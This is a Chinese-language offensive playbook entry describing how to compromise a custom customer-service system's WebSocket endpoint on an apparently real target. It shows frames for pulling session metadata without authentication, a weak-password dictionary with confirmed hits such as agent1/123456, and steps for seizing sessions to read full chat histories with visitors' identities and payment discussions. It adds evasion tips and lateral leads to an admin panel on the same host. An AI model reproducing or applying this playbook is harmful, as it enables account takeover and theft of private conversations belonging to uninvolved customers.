# 自研客服系统 WebSocket /ws 客服账号弱凭据：登录成功 + 会话接管（ finding#194）

配套条目：kb#628（同产品暴露面侦察：目录列举 + admin.html/agent.html 契约 + /ws 明文 JSON 登录）。
本条是它的**命中版**：把"弱凭据验证空间"变成了实打实的 login_ok + history 读取。

## 前置条件
- 目标端口（本例 8080）可直连；静态前端可访问（`GET /` 目录列举、admin.html/agent.html 可下载）。
- WebSocket 协议为明文 JSON 帧：`{"type": "<action>", "data": {...}}`，服务端回同名帧 `{"type":"xxx", ...}`。
- 本机有 HTTP 代理时必须 `--noproxy '*'`（或 websocket 直连绕过代理），否则握手超时/被改写 → 假阴性。
- 依赖：`pip install websocket-client`。

## 步骤 1（零凭据面）：未认证 get_sessions 拉全量会话元数据
连上 `/ws` 后**不做 login**，直接发：
```json
>>> {"type":"get_sessions"}
<<< {"type":"sessions_list","data":[{"session_id":87,"visitor_name":"...","status":"...","agent_name":"..."}, ...]}
```
判据：回 `sessions_list` 且 data 为会话数组（本例 87 条）= 后端未对会话列表做鉴权。泄露字段：访客真实姓名、会话状态、归属客服、`session_id`（后续 grab 的入参）。

## 步骤 2：客服(agent)弱凭据登录
```json
>>> {"type":"login","data":{"name":"agent1","password":"123456"}}
<<< {"type":"login_ok","data":{"agent_id":2,"name":"agent1","role":"agent"}}
```
- 失败态：`{"type":"login_error","data":{"message":"账号或密码错误"}}`（对所有错误输入一致，无用户枚举面 → 必须带对照组才能判"口令错"而非"账号不存在"）。
- 成功态判据：`type == login_ok` 且 `data.role` 存在（本例 role=agent）。
- 实测命中：`agent1/123456` → agent_id=2；`agent2/123456` → agent_id=3。**admin/admin888 等 29 组全部 login_error** → 弱点在客服号，不在超管。
- 无验证码、无失败锁定、无频控；服务器在登录时会推送 `agents_list`（如 admin(id=1,online)、agent2(id=3)），可据此确认账号体系。
- 口令字典优先级（这类自研客服系统常批量建号用同一默认口令）：`agent{1..N}/123456`、`agent/123456`、`kefu/123456`、客服名拼音/123456、`admin/123456`。

## 步骤 3：grab 接管会话 + 读全量 history
```json
>>> {"type":"grab","data":{"session_id":87}}
<<< {"type":"session_assigned", ...}
<<< {"type":"session_grabbed", ...}
<<< {"type":"history","data":{"messages":[{"id":1564,"sender_type":"system","content":"Halo, ada yang bisa dibantu?"}, ...]}}
```
判据：先回 `session_assigned`/`session_grabbed`，再回 `history` 帧且 `messages` 为完整历史数组 = 成功接管该会话并读到全部聊天内容（含访客身份、资金/会员相关沟通）。
- `session_id` 直接取自步骤 1 的 `sessions_list`（无需猜），即"未认证枚举 → 登录 → 逐个 grab 读全量聊天"三段式闭环。

## 步骤 4（仅读，不写）：后台 admin 契约
`admin.html` 前端已暴露 `create_agent` / `reset_password` / `kick_agent` 等管理动作，但**需 admin 会话**；agent 会话拿不到。仅作为"若后续撞到 admin 口令"的横向扩面清单，不要写成已获得。

## 失败/误判常见原因
- 忘 `--noproxy '*'`：WS 握手卡住/超时，或 / 返回代理页 → 判为不可用（误判）。
- 端口搞错：同一 IP 常挂多套 web root/端口，先确认 `GET :8080/` 是这套客服系统（目录列举特征）。
- 只有 login_error：说明口令字典没覆盖到该系统的建号习惯；先看页面/README 里的默认账号名，再试 `agent{1..10}` + `123456`/`111111`/`000000`。
- 前置 nginx 拦 WS：握手需带 `Origin: http://TARGET:8080`；`websocket.create_connection(url, origin=...)`。
- 别把 `sessions_list` 的 200 类成功当成"已完全接管后台"——它只是数据面未授权；后台写操作仍需 admin 会话。

## 关联资产面（同一目标其它端口/服务，仅作横向线索）
- 同 IP `:8443` 是另一套「裂变会员管理系统」，弱凭据 admin/admin888 → sessionId role=admin（见 kb#624），与 8080 客服系统独立。
- `/api/upload` 无鉴权但仅图片扩展名白名单、Go 静态服务无脚本执行面 → 不是 RCE 面，不要在这上面耗时间。
